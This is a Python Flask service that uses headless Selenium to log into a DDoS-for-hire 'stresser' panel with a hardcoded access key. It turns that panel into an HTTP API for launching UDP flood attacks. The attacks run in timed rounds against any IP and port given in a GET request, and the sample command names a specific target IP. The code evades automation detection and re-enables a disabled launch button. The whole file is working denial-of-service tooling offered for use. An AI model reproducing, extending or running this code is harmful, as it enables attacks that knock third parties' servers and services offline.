from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys

app = Flask(__name__)
task_queue = queue.Queue()

# --- CONFIG ---
BASE_URL = "https://retrostress.net"
ACCESS_KEY = "3a0b068d9f704dada8a68f099427d885cad23982e5e8452eb2c790d8d5c82d44"

driver = None
wait = None

def setup_browser():
    chrome_options = Options()
    chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    chrome_options.add_argument("--disable-gpu")
    
    service = Service(ChromeDriverManager().install())
    driver = webdriver.Chrome(service=service, options=chrome_options)
    return driver

def init_session():
    global driver, wait
    print("[*] Initializing Session...")
    
    driver = setup_browser()
    wait = WebDriverWait(driver, 30)
    
    driver.get(f"{BASE_URL}/auth")
    time.sleep(5)
    
    try:
        key_input = wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
        key_input.send_keys(ACCESS_KEY)
        print("[+] Access key entered")
        time.sleep(2)
        
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
        print("[+] Login clicked")
        
        time.sleep(10)
        driver.get(f"{BASE_URL}/panel")
        time.sleep(5)
        print("[+] Panel loaded")
        return True
        
    except Exception as e:
        print(f"[-] Init Error: {e}")
        return False

def clear_field(element):
    element.click()
    element.send_keys(Keys.CONTROL + "a")
    element.send_keys(Keys.BACKSPACE)
    time.sleep(0.2)

def launch_attack(target_ip, target_port, duration):
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    driver.get(f"{BASE_URL}/panel")
    time.sleep(3)
    
    # Remove overlays
    driver.execute_script("""
        var overlays = document.querySelectorAll('.mud-overlay');
        overlays.forEach(el => el.remove());
    """)
    time.sleep(0.5)
    
    # Fill IP
    ip_input = driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
    clear_field(ip_input)
    ip_input.send_keys(target_ip)
    
    # Fill Port
    port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
    clear_field(port_input)
    port_input.send_keys(str(target_port))
    time.sleep(0.5)
    
    # Select UDP
    udp_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'ALL')]")
    for btn in udp_btns:
        if "ALL" in btn.text:
            driver.execute_script("arguments[0].click();", btn)
            break
    time.sleep(0.5)
    
    # Select method
    method_inputs = driver.find_elements(By.CSS_SELECTOR, ".method-autocomplete input")
    if method_inputs:
        clear_field(method_inputs[0])
        method_inputs[0].send_keys("STUN")
        time.sleep(0.5)
        method_inputs[0].send_keys(Keys.ENTER)
    time.sleep(0.5)
    
    # Set duration
    duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
    if len(duration_inputs) > 1:
        clear_field(duration_inputs[1])
        duration_inputs[1].send_keys(str(duration))
    time.sleep(0.5)
    
    # Click execute
    execute_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
    driver.execute_script("arguments[0].removeAttribute('disabled');", execute_btn)
    time.sleep(0.5)
    driver.execute_script("arguments[0].click();", execute_btn)
    
    print(f"[✓] Attack sent!")
    return True

def worker():
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        try:
            rounds = max(1, int(total_time) // 30)
            
            for round_num in range(rounds):
                print(f"\n[*] Round {round_num + 1}/{rounds}")
                
                success = launch_attack(target_ip, target_port, 30)
                
                if success and round_num < rounds - 1:
                    print(f"[*] Waiting 30 seconds...")
                    time.sleep(30)
                    
            print(f"\n[✓] Attack completed!")
            
        except Exception as e:
            print(f"[-] Error: {e}")
            
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')
    
    if not ip:
        return jsonify({"status": "error", "message": "IP required"}), 400
    if not port:
        return jsonify({"status": "error", "message": "Port required"}), 400
    if not requested_time:
        return jsonify({"status": "error", "message": "Time required"}), 400
    
    task_queue.put((ip, port, requested_time))
    rounds = max(1, int(requested_time) // 30)
    
    return jsonify({
        "status": "Attack Started",
        "Devloper": "@Atinnn_00",
        "ip": ip,
        "port": port,
        "duration": int(requested_time),
        "rounds": rounds,
        "Attack Round": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "queue_size": task_queue.qsize()
    })

if __name__ == "__main__":
    print("="*60)
    print("RETROSTRESS API - WORKING VERSION")
    print("="*60)
    
    if not init_session():
        print("[-] Failed to initialize")
        sys.exit(1)
    
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n📡 TEST:")
    print("   curl 'http://localhost:5001/api?ip=20.198.76.208&port=28828&time=180'")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)